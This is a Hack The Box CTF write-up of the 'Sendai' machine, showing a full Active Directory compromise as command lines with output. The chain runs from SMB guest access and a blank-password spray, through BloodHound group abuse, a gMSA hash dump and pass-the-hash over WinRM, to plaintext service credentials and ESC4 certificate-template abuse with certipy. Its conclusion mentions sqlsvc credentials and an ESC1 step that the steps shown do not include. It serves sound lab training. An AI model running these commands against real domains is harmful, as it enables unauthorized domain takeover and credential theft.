# Sendai

> Imported from `/mnt/hgfs/CTF/HTB/Sendai.pdf`
> Category: `misc`

Sendai




Sendai
https://app.hackthebox.com/machines/Sendai




IP


  10.129.234.66


Domain/Host


  DC.sendai.vl sendai.vl



        Info

     Sendai starts with a password spray attack to obtain initial credentials for two users. These
     users belong to a group that can perform several AD hops to retrieve a GMSA password and
     gain a shell. From there, two attack paths emerge:

     ESC4 Path: Credentials for another user are discovered in the command line of a running
     service. With this user’s privileges, ADCS access is leveraged to exploit ESC4.




Nmap Results




SMB Guest Login
We generate hosts file from SMB scan

  nxc smb 10.129.234.66 --generate-hosts-file /etc/hosts



We enumerate SMB on dc.sendai.vl as guest

  nxc smb dc.sendai.vl -u 'guest' -p ''




We enumerate SMB shares with guest creds ✅

  smbmap -H dc.sendai.vl -d 'sendai.vl' -u 'guest' -p ''


     Whe have two interessting Shares
     sendai
     Users




We access SMB share anonymously 📂

  smbclient //10.129.234.66/Users -N


     I was check that Share, nothing interesting there




We access sendai SMB share anonymously 📂

  smbclient //10.129.234.66/sendai -N




We download incident.txt

  get incident.txt



We recursively enumerate SMB shares with guest creds

(I use a old Version of smbmap 4.8.2 for File listing )


  smbmap_old.py -H dc.sendai.vl -d 'sendai.vl' -u 'guest' -p '' -R


     Nothing Interesting there ⚠️




incident.txt


  Dear valued employees,


  We hope this message finds you well. We would like to inform you about an important
  security update regarding user account passwords. Recently, we conducted a thorough
  penetration test, which revealed that a significant number of user accounts have weak and
  insecure passwords.


  To address this concern and maintain the highest level of security within our
  organization, the IT department has taken immediate action. All user accounts with
  insecure passwords have been expired as a precautionary measure. This means that affected
  users will be required to change their passwords upon their next login.


  We kindly request all impacted users to follow the password reset process promptly to
  ensure the security and integrity of our systems. Please bear in mind that strong
  passwords play a crucial role in safeguarding sensitive information and protecting our
  network from potential threats.


  If you need assistance or have any questions regarding the password reset procedure,
  please don't hesitate to reach out to the IT support team. They will be more than happy
  to guide you through the process and provide any necessary support.


  Thank you for your cooperation and commitment to maintaining a secure environment for all
  of us. Your vigilance and adherence to robust security practices contribute significantly
  to our collective safety.



        Info

     The text explains that a penetration test revealed many user accounts with weak passwords .
     To protect security, those accounts were proactively expired, meaning affected users must
     change their password at their next login. Employees are asked to reset their passwords
     promptly and are reminded of the importance of strong passwords for safeguarding sensitive
     data.



We extract user list via RID brute-force ✅

  nxc smb dc.sendai.vl -u guest -p '' --rid-brute | grep SidTypeUser | cut -d'\' -f2 | cut
  -d' ' -f1 > users.txt



We password spray with empty password ✅

  nxc smb DC.sendai.vl -u users.txt -p '' --continue-on-success


     Elliot.Yates and Thomas.Powell both return STATUS_PASSWORD_MUST_CHANGE , which is exactly
     what I’d expect since their accounts are set to require a password change.




We change Thomas.Powell creds 🔑

  nxc smb DC.sendai.vl       -u Thomas.Powell -p '' -M change-password -o NEWPASS='pa$$w0rd'




Bloodhound Enumeration
We enumerate the domain with Thomas.Powell

  bloodhound-python -u 'Thomas.Powell' -p 'pa$$w0rd' -d 'sendai.vl' -c All -ns
  10.129.234.66 --dns-tcp --zip




thomas.powell is member in the Support Group

The Support Group have GenericAll Rights on admscv Group

(that means we can add tomas to the admsvc Group)




The admsvc Group has ReadGMSAPassword over the MGTSVC$ User




MGTSVC$ User is in the Remote Management Group

(thats is our entry Point)




Attack Chain ⛓️
We add Thomas.Powell to admsvc group ✅

  bloodyAD -u 'Thomas.Powell' -p 'pa$$w0rd' -d 'sendai.vl' --host 'DC.sendai.vl' add
  groupMember "admsvc" 'Thomas.Powell'




We enumerate gMSA passwords with Thomas.Powell ✅

  nxc ldap DC.sendai.vl -u 'Thomas.Powell' -p 'pa$$w0rd' --gmsa


     We got the NTLM Hash from MGTSVC$ 9ed35c68b88f35007aa32c14c1332ce7




User Flag 🏁
We access DC via Evil-WinRM with mgtsvc$ hash

  evil-winrm -i DC.sendai.vl -u 'sendai.vl\mgtsvc$' -H '9ed35c68b88f35007aa32c14c1332ce7'



We grab the User Flag from c:\

  type C:\user.txt




Lateral Movement
We enumerate processes

  Get-Process




We search registry services for EC2Launch

  Get-ChildItem -Path HKLM:\SYSTEM\CurrentControlSet\services | Get-ItemProperty | Select-
  Object ImagePath | Select-String ec2


     Service Starts from C:\Program Files\Amazon\EC2Launch\service\EC2LaunchService.exe




We search registry services for MicrosoftEdge

  Get-ChildItem -Path HKLM:\SYSTEM\CurrentControlSet\services | Get-ItemProperty | Select-
  Object ImagePath | Select-String MicrosoftEdge



        Fail

     These entries do not contain any sensitive information or credentials , so we focused our
     attention on the custom helpdesk service, which looked more promising for credential
     discovery.




We search registry services for helpdesk

  Get-ChildItem -Path HKLM:\SYSTEM\CurrentControlSet\services | Get-ItemProperty | Select-
  Object ImagePath | Select-String helpdesk



        Success

     This misconfiguration revealed the domain username clifford.davey and its associated
     password in plaintext .




        Info

     After obtaining a shell on the Domain Controller as the mgtsvc$ service account, our goal was
     to escalate privileges. We followed a structured post-exploitation methodology:

      1. Process and Service Enumeration:
         We reviewed all running processes to identify custom software or unusual services. One
         process stood out: a service named “helpdesk,” suggesting an internally developed tool or
         script.
      2. Understanding Windows Service Storage:
         From prior experience, we know that Windows stores service configurations under the
          HKLM\SYSTEM\CurrentControlSet\Services registry path. This key often contains not only
         the executable path but also startup arguments. Administrators sometimes embed
         credentials directly into these command-line parameters to automate service execution.
      3. Targeted Search:
         We performed a targeted search in these registry entries for “helpdesk,” and discovered
         its configuration string contained plaintext credentials for a domain user.

     Summary:
     We combined process enumeration, knowledge of how Windows services are configured, and
     targeted registry inspection to uncover these stored credentials. This method is a standard
     step in AD post-exploitation to locate hardcoded credentials and pivot further.



We authenticate SMB with clifford.davey creds

  nxc smb DC.sendai.vl -u clifford.davey -p RFmoB2WplgE_3p


     The Creds are Valid




Clifford.Davey is a member of the CA-Operators group

(8This indicated that ADCS might be of interest, prompting us to take a closer look)




Privesc
We enumerate vulnerable cert templates with Clifford.Davey

  certipy-ad find -u 'Clifford.Davey'@'sendai.vl' -p 'RFmoB2WplgE_3p' -dc-ip 10.129.234.66
  -vulnerable -enabled




20250831092326_Certipy.txt

     We have an ESC4 Vulnerability


  ... snipped
        Template Name                            : SendaiComputer
        Display Name                             : SendaiComputer
        Certificate Authorities                  : sendai-DC-CA
        Enabled                                  : True
        Client Authentication                    : True
        Enrollment Agent                         : False
        Any Purpose                              : False
        Enrollee Supplies Subject                : False
        Certificate Name Flag                    : SubjectAltRequireDns
        Enrollment Flag                          : AutoEnrollment
        Extended Key Usage                       : Server Authentication
                                                   Client Authentication
        Requires Manager Approval                : False
        Requires Key Archival                    : False
        Authorized Signatures Required           : 0
        Schema Version                           : 2
        Validity Period                          : 100 years
        Renewal Period                           : 6 weeks
        Minimum RSA Key Length                   : 4096
        Template Created                         : 2023-07-11T12:46:12+00:00
        Template Last Modified                   : 2023-07-11T12:46:19+00:00
        Permissions
          Enrollment Permissions
               Enrollment Rights                 : SENDAI.VL\Domain Admins
                                                   SENDAI.VL\Domain Computers
                                                   SENDAI.VL\Enterprise Admins
          Object Control Permissions
               Owner                             : SENDAI.VL\Administrator
               Full Control Principals           : SENDAI.VL\Domain Admins
                                                   SENDAI.VL\Enterprise Admins
                                                   SENDAI.VL\ca-operators
               Write Owner Principals            : SENDAI.VL\Domain Admins
                                                   SENDAI.VL\Enterprise Admins
                                                   SENDAI.VL\ca-operators
               Write Dacl Principals             : SENDAI.VL\Domain Admins
                                                   SENDAI.VL\Enterprise Admins
                                                   SENDAI.VL\ca-operators
               Write Property Enroll             : SENDAI.VL\Domain Admins
                                                   SENDAI.VL\Domain Computers
                                                   SENDAI.VL\Enterprise Admins
        [+] User Enrollable Principals           : SENDAI.VL\Domain Computers
                                                   SENDAI.VL\ca-operators
        [+] User ACL Principals                  : SENDAI.VL\ca-operators
        [!] Vulnerabilities
          ESC4                                   : User has dangerous permissions.




Enumerate the Administrator SID (Without SID we got an error)

  ldapsearch -H ldap://10.129.234.66 -D 'clifford.davey@sendai.vl' -w 'RFmoB2WplgE_3p' -b
  "DC=sendai,DC=vl" "(sAMAccountName=Administrator)" objectSid | grep 'objectSid::' | cut -
  d' ' -f2 | base64 -d | python3 -c 'import sys;d=sys.stdin.buffer.read();sid="S-
  "+str(d[0])+"-"+str(int.from_bytes(d[2:8],"little"));sid+="-"+"-
  ".join(str(int.from_bytes(d[i:i+4],"little")) for i in range(8,len(d),4));print(sid)'




We activate the Certipy virtual environment

(I use a older certipy Version for ESC4)


  source '/usr/local/bin/certipy42-env/bin/activate'


We modify the SendaiComputer template

  certipy template -u 'clifford.davey' -p 'RFmoB2WplgE_3p' \
  -template SendaiComputer -dc-ip 10.129.234.66 -save-old




We request a certificate for Administrator

  certipy req -u 'clifford.davey' -p 'RFmoB2WplgE_3p' \
  -ca sendai-DC-CA -template SendaiComputer \
  -upn administrator@sendai.vl \
  -sid S-1-5-21-3085872742-570972823-736764132-500 \
  -dc-ip 10.129.234.66




We restore the SendaiComputer template

  certipy template -u 'clifford.davey' -p 'RFmoB2WplgE_3p' \
  -template SendaiComputer -dc-ip 10.129.234.66 \
  -configuration SendaiComputer.json




We authenticate as Administrator using certificate ✅

  certipy auth -pfx administrator.pfx -dc-ip 10.129.234.66




Root Flag 🏁💀
We access DC via Evil-WinRM with Administrator hash ✅

  evil-winrm -i DC.sendai.vl -u 'sendai.vl\administrator' -H
  'cfb106feec8b89a3d98e14dcbe8d087a'



We get the Root Flag

  type C:\Users\Administrator\Desktop\root.txt




        Info

     📝 Conclusion
     The Sendai machine illustrates how multiple small misconfigurations in an Active Directory
     environment can be chained together to achieve full domain compromise.

     We began with SMB guest access and RID brute forcing to enumerate all domain users. A
     password spray with a blank password exposed accounts with expired credentials, allowing us
     to reset one and gain an initial foothold. From there, we located service credentials in network
     shares, which granted us access to the sqlsvc account.

     BloodHound analysis revealed our ability to dump the password of the GMSA account
     mgtsvc$ , providing us with shell access on the Domain Controller. Further registry
     enumeration exposed hardcoded credentials for clifford.davey , a member of the CA-
     Operators group.

     Abusing this group’s permissions over the SendaiComputer certificate template allowed us to
     perform an ESC4 escalation. By issuing a certificate for the Administrator account and
     authenticating with it, we successfully obtained administrative credentials and complete
     control over the domain.

     Attack Path Overview:

        SMB Guest Access → RID Brute → User Enumeration
        Blank Password Spray → Password Reset → Initial Foothold
        Shares → SQL Service Credentials
        BloodHound → GMSA Hash Dump → DC Shell
        Registry Enumeration → Helpdesk Credentials
        CA-Operators → ESC4/ESC1 Abuse → Administrator Certificate
        Full Domain Compromise




                                                       1/1
